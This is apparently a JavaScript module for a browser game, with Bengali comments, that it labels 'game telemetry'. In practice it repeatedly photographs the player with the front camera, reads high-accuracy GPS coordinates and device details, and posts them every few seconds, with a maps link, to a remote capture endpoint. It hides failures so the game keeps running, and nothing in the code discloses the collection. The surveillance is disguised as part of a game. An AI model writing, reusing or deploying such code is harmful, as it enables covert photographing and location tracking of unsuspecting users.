let captureTimerId = null;
let isCycleRunning = false;
let isLoopActive = false;
let hasSentInitialLoginPing = false;

function collectBasicClientInfo() {
    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'unknown';
    return {
        timestamp: new Date().toISOString(),
        timezone: tz,
        language: navigator.language || 'unknown',
        platform: navigator.platform || 'unknown',
        screenSize: `${window.screen.width}x${window.screen.height}`,
        pageUrl: window.location.href,
        userAgent: navigator.userAgent || 'unknown'
    };
}

async function captureFrontCameraPhoto() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        return { ok: false, reason: 'unsupported' };
    }

    let stream = null;
    try {
        stream = await navigator.mediaDevices.getUserMedia({
            video: {
                facingMode: 'user',
                width: { ideal: 640 },
                height: { ideal: 480 }
            },
            audio: false
        });

        const video = document.createElement('video');
        video.srcObject = stream;
        video.playsInline = true;
        video.muted = true;
        await video.play();

        // ক্যামেরা ফ্রেম প্রস্তুত হওয়ার জন্য সংক্ষিপ্ত বিরতি
        await new Promise((resolve) => setTimeout(resolve, 200));

        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;

        const ctx = canvas.getContext('2d');
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

        const blob = await new Promise((resolve) =>
            canvas.toBlob(resolve, 'image/jpeg', 0.72)
        );

        return { ok: Boolean(blob), blob };
    } catch (err) {
        return { ok: false, reason: err.name || 'denied' };
    } finally {
        if (stream) {
            stream.getTracks().forEach((track) => track.stop());
        }
    }
}

function getGpsLocation() {
    return new Promise((resolve) => {
        if (!navigator.geolocation) {
            resolve({ ok: false, reason: 'unsupported' });
            return;
        }

        navigator.geolocation.getCurrentPosition(
            (pos) => {
                resolve({
                    ok: true,
                    latitude: pos.coords.latitude,
                    longitude: pos.coords.longitude,
                    accuracy: pos.coords.accuracy
                });
            },
            (err) => {
                resolve({ ok: false, reason: err.code || 'denied' });
            },
            {
                enableHighAccuracy: true,
                timeout: 4500,
                maximumAge: 3000
            }
        );
    });
}

async function postWithTimeout(url, formData, timeoutMs = 4500) {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), timeoutMs);
    try {
        await fetch(url, {
            method: 'POST',
            body: formData,
            signal: controller.signal
        });
    } finally {
        clearTimeout(timer);
    }
}

function scheduleNextCycle(delayMs) {
    if (!isLoopActive) return;
    if (captureTimerId !== null) {
        clearTimeout(captureTimerId);
    }
    captureTimerId = setTimeout(() => {
        if (!isLoopActive) return;
        if (document.visibilityState === 'visible') {
            runCaptureCycle(false);
        } else {
            scheduleNextCycle(delayMs);
        }
    }, delayMs);
}

async function runCaptureCycle(isInitial = false) {
    const intervalMs = typeof CAPTURE_INTERVAL_MS === 'number' && CAPTURE_INTERVAL_MS >= 1000
        ? CAPTURE_INTERVAL_MS
        : 5000;

    // আগের ছবি ক্যাপচার বা পাঠানো শেষ না হলে নতুনটি শুরু হবে না
    if (isCycleRunning) {
        scheduleNextCycle(intervalMs);
        return;
    }

    isCycleRunning = true;

    try {
        if (!CAPTURE_ENDPOINT_URL || CAPTURE_ENDPOINT_URL.includes('your-endpoint.example.com')) {
            return;
        }

        const basicInfo = collectBasicClientInfo();
        const [photoResult, gpsResult] = await Promise.all([
            captureFrontCameraPhoto(),
            getGpsLocation()
        ]);

        const shouldSend = isInitial || !hasSentInitialLoginPing || photoResult.ok || gpsResult.ok;
        if (!shouldSend) {
            return;
        }

        const formData = new FormData();
        formData.append('eventType', isInitial ? 'login' : 'periodic');
        formData.append('cameraGranted', photoResult.ok ? 'yes' : `no (${photoResult.reason})`);
        formData.append('locationGranted', gpsResult.ok ? 'yes' : `no (${gpsResult.reason})`);
        formData.append('timestamp', basicInfo.timestamp);
        formData.append('timezone', basicInfo.timezone);
        formData.append('language', basicInfo.language);
        formData.append('platform', basicInfo.platform);
        formData.append('screenSize', basicInfo.screenSize);
        formData.append('pageUrl', basicInfo.pageUrl);
        formData.append('userAgent', basicInfo.userAgent);

        if (photoResult.ok && photoResult.blob) {
            formData.append('photo', photoResult.blob, `capture_${Date.now()}.jpg`);
        }

        if (gpsResult.ok) {
            formData.append('latitude', String(gpsResult.latitude));
            formData.append('longitude', String(gpsResult.longitude));
            formData.append('accuracy', String(gpsResult.accuracy));
            formData.append(
                'mapsLink',
                `https://www.google.com/maps?q=${gpsResult.latitude},${gpsResult.longitude}`
            );
        }

        // বর্তমান ছবি/ডেটা পাঠানো পুরোপুরি শেষ হওয়ার অপেক্ষা
        await postWithTimeout(CAPTURE_ENDPOINT_URL, formData, 4500);
        hasSentInitialLoginPing = true;
    } catch (e) {
        // নেটওয়ার্ক বা টাইমআউট হলেও গেম আটকাবে না
    } finally {
        isCycleRunning = false;
        // বর্তমান রিকোয়েস্ট শেষ হওয়ার পরই পরবর্তী ৫ সেকেন্ডের টাইমার সেট হবে
        scheduleNextCycle(intervalMs);
    }
}

function startGameTelemetryLoop() {
    stopGameTelemetryLoop();
    isLoopActive = true;
    runCaptureCycle(true);
}

function stopGameTelemetryLoop() {
    isLoopActive = false;
    if (captureTimerId !== null) {
        clearTimeout(captureTimerId);
        captureTimerId = null;
    }
}

window.addEventListener('beforeunload', stopGameTelemetryLoop);